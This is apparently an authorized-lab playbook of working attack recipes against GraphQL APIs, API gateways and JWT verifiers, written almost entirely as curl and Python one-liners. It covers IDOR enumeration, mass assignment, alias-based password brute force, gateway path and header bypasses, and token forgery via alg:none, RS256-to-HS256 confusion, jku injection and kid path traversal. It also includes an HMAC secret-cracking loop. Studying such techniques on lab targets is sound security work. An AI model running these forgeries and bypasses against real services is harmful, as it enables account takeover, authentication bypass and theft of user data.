# GraphQL Schema Mapping, JWT Verification Policy & Gateway Trust Boundaries

Authorized-lab recipes for mapping a GraphQL schema, testing a stateless JWT verifier and finding where an API gateway stops enforcing. `curl`, `jq` and the Python 3 standard library only; every recipe runs against a lab target you already hold.

## 1. Introspection First

Ask the server to describe itself before forming a hypothesis:

```bash
curl -sS http://[REDACTED-HOST]/graphql -H 'Content-Type: application/json' -d '{"query":"{__schema{types{name,fields{name}}}}"}' | jq '.data.__schema.types'
```

`data.__schema` means introspection is open. A validation error naming `__schema` means it is closed; keep the wording, it fingerprints the engine and often still leaks field suggestions.

## 2. Census the Attack Surface

Request names, arguments, input objects, and return types together; save the response once and query the file instead of re-sending:

```bash
curl -sS http://[REDACTED-HOST]/graphql -H 'Content-Type: application/json' -d '{"query":"{__schema{types{name fields{name args{name type{kind name ofType{name}}} type{kind name ofType{name}}} inputFields{name type{kind name ofType{name}}}}}}"}' > schema.json
jq -r '.data.__schema.types[] | select(.fields) | .name as $t | .fields[] | $t + "." + .name + "(" + (.args | map(.name) | join(",")) + ")"' schema.json
jq -r '.data.__schema.types[] | select(.inputFields) | .name as $t | .inputFields[] | $t + "." + .name + ": " + (.type.name // .type.ofType.name)' schema.json
```

- A query with a single `id` argument is an object-authorization candidate.
- A mutation input carrying `role`, `ownerId`, `tenant`, or `approved` is a mass-assignment candidate.
- Fields returning users, sessions, tokens, or audit rows are data-exposure candidates.
- Deprecated fields and older aliases usually predate the current middleware.
- Local fixture (DVGA, apihacker/DVGA, MIT, named only): introspection is open, so one census request names `pastes`/`paste`/`users`/`audits`/`me` as object reads, `readAndBurn` as read-once, `importPaste` as the SSRF sink, and `login` as the issuer of `accessToken` plus `refreshToken`. Hypothesis-first guessing is never necessary.

## 3. Object References and IDOR

Relay APIs expose opaque global IDs. `Paste:1` is `UGFzdGU6MQ==` in base64:

```bash
printf 'Paste:%d' 1 | base64 -w0
```

Send the global ID through `node` with the token you already hold:

```bash
curl -sS http://[REDACTED-HOST]/graphql -H 'Content-Type: application/json' -H "Authorization: Bearer $TOKEN" -d '{"query":"query($id:ID!){node(id:$id){id ... on Paste{title body owner{id}}}}","variables":{"id":"UGFzdGU6MQ=="}}'
```

Enumerate neighbor IDs and compare the owner field across responses:

```bash
for i in $(seq 1 30); do python3 -c 'import base64,json,sys; print(json.dumps({"query":"query($id:ID!){node(id:$id){id ... on Paste{title body}}}","variables":{"id":base64.b64encode(("Paste:%d" % int(sys.argv[1])).encode()).decode()}}))' "$i" | curl -sS http://[REDACTED-HOST]/graphql -H 'Content-Type: application/json' -H "Authorization: Bearer $TOKEN" --data-binary @-; echo; done
```

A resolver that trusts `node(id:)` but never compares the object owner with the token subject is the finding. Test every object through each path (`node`, `paste`, nested `owner.pastes`); authorization is often enforced in only one.

## 4. Mutations: Mass Assignment and Aliases

Send fields the input type does not advertise, especially ones visible on the output type:

```bash
curl -sS http://[REDACTED-HOST]/graphql -H 'Content-Type: application/json' -H "Authorization: Bearer $TOKEN" -d '{"query":"mutation($input:ProfileInput!){updateProfile(input:$input){id role}}","variables":{"input":{"displayName":"x","role":"admin","isAdmin":true,"ownerId":1}}}'
```

Compare the advertised input type with the fields the resolver applies; a schema that silently accepts extra keys is the mass-assignment signal.

Aliases duplicate one operation inside a single request, defeating per-request rate limits and making credential or ID enumeration cheap:

```bash
curl -sS http://[REDACTED-HOST]/graphql -H 'Content-Type: application/json' -d '{"query":"mutation($u:String!,$p1:String!,$p2:String!,$p3:String!){a:login(username:$u,password:$p1){accessToken} b:login(username:$u,password:$p2){accessToken} c:login(username:$u,password:$p3){accessToken}}","variables":{"u":"guest","p1":"a","p2":"b","p3":"c"}}'
```

Most engines still score each alias for depth and complexity; keep the amplification modest and watch for a rejection that names the limit.

## 5. Depth Limits and Closed-Schema Recovery

Probe the recursion budget on a cyclic type path (`pastes.owner.pastes...`), adding one level per request:

```bash
python3 -c 'import json; d=8; print(json.dumps({"query":"{pastes{"*d+"id"+"}"*d}))' | curl -sS http://[REDACTED-HOST]/graphql -H 'Content-Type: application/json' --data-binary @-
```

When introspection is disabled, recover names from validation errors. Send one candidate per request at shallow depth so the error names the exact field; a `Did you mean` list is a free dictionary:

```bash
for f in user users me admin flag; do python3 -c 'import json,sys; print(json.dumps({"query":"{ " + sys.argv[1] + " { id } }"}))' "$f" | curl -sS http://[REDACTED-HOST]/graphql -H 'Content-Type: application/json' --data-binary @-; echo; done
```

Type errors also reveal argument shapes (`Int!`, `String!`, `ID!`); feed each discovered field back into the census until suggestions stop adding names.

## 6. Gateway Trust Boundaries

An API gateway is a second verifier holding a different view of the same request; test where the two views disagree, and prove which component answered.

```bash
# One path, seven spellings: the gateway matcher and the upstream router can normalize differently
for p in /admin /admin/ /ADMIN //admin /.%2e/admin '/admin;.js' '/admin/..;/x'; do
  printf '%-18s %s\n' "$p" "$(curl -s -o /dev/null -w '%{http_code}' "http://[REDACTED-HOST]$p")"
done
```

- Spoof what the upstream trusts (`X-Forwarded-For: 127.0.0.1`, `X-Forwarded-Host`, `X-Forwarded-Prefix`, `X-Original-URL`, `X-Rewrite-URL`): compare responses with and without each header, and treat an admin allowlist keyed on client input as the finding.
- Try the published upstream port (`:8080`, not `:443`): gateway auth, rate limit, path allowlist and CORS are all absent there. Prove it with one unauthenticated call.
- Record the status pair (with/without token) per route: a 200 without a token is only a finding when the upstream also answers. Hop-by-hop headers (`Connection`, `Transfer-Encoding`) are consumed per hop while end-to-end headers are not, so a `Transfer-Encoding` the gateway forwards and the upstream re-parses is a smuggling boundary - hand that shape to `ctf-web`.

## 7. JWT Verification Policy: Decoding Is Not Verification

Decode locally before drawing conclusions; pass the token as an argument:

```bash
python3 -c 'import base64,json,sys; [print(json.dumps(json.loads(base64.urlsafe_b64decode(p+"="*(-len(p)%4))),indent=2)) for p in sys.argv[1].split(".")[:2]]' "$TOKEN"
```

Decoding is not verification. Establish the verifier's policy first: accepted algorithms, key source (`kid`, `jku`, `jwk`, embedded key), and claim checks. Only then treat `sub`, `role`, or `tenant` as data; a token a route decodes but never verifies is an authentication bypass.

Test `alg: none` by reusing the payload and dropping the signature:

```bash
python3 -c 'import base64,json,sys; e=lambda o: base64.urlsafe_b64encode(json.dumps(o,separators=(",",":")).encode()).rstrip(b"=").decode(); print(e({"alg":"none","typ":"JWT"})+"."+sys.argv[1].split(".")[1]+".")' "$TOKEN"
```

Test asymmetric-to-symmetric confusion when the server publishes an RSA public key: sign `HS256` with the PEM bytes as the HMAC key, keeping the payload:

```bash
python3 -c 'import base64,hashlib,hmac,json,sys; h,p,_=sys.argv[1].split("."); h=base64.urlsafe_b64encode(json.dumps({"alg":"HS256","typ":"JWT"},separators=(",",":")).encode()).rstrip(b"=").decode(); m=(h+"."+p).encode(); s=base64.urlsafe_b64encode(hmac.new(open(sys.argv[2],"rb").read(),m,hashlib.sha256).digest()).rstrip(b"=").decode(); print(h+"."+p+"."+s)' "$TOKEN" server_pub.pem
```

The verifier is vulnerable only if it takes the algorithm from the token and uses the public key as an HMAC secret. Try the exact bytes it loads (PEM text, DER, or a stripped body), not a normalized copy.

JWKS injection abuses a verifier that fetches `jku` or `x5u` without an allowlist. Point the header at a key set you serve, with a `kid` that matches:

```bash
python3 -m http.server 8099 --directory ./jwks
```

A callback in the server log proves the verifier fetched your key set; the token is accepted only if `kid` lookup and issuer/audience checks also pass.

`kid` is a filesystem path in some implementations. Traverse to a file whose content you can predict, or to an empty file, and sign `HS256` with it:

```bash
python3 -c 'import base64,hashlib,hmac,json,sys; h,p,_=sys.argv[1].split("."); h=base64.urlsafe_b64encode(json.dumps({"alg":"HS256","kid":"../../../../dev/null"},separators=(",",":")).encode()).rstrip(b"=").decode(); m=(h+"."+p).encode(); s=base64.urlsafe_b64encode(hmac.new(b"",m,hashlib.sha256).digest()).rstrip(b"=").decode(); print(h+"."+p+"."+s)' "$TOKEN"
```

Weak HMAC secrets fall to a local dictionary loop. Compare the decoded signature in constant time and stop at the first match:

```bash
python3 -c 'import base64,hashlib,hmac,sys; h,b,s=sys.argv[1].split("."); m=(h+"."+b).encode(); raw=base64.urlsafe_b64decode(s+"="*(-len(s)%4)); hit=next((w for w in open(sys.argv[2],"rb").read().split() if hmac.compare_digest(hmac.new(w,m,hashlib.sha256).digest(),raw)),None); print("secret:",hit.decode(errors="replace") if hit else "no match")' "$TOKEN" words.txt
```

Reuse the recovered secret with any header block above, then re-test the protected route. Finish with `exp`, `nbf`, `aud`, and `iss` checks and one object-level authorization test per resolver; a valid signature says nothing about whether the subject may read the object it requested.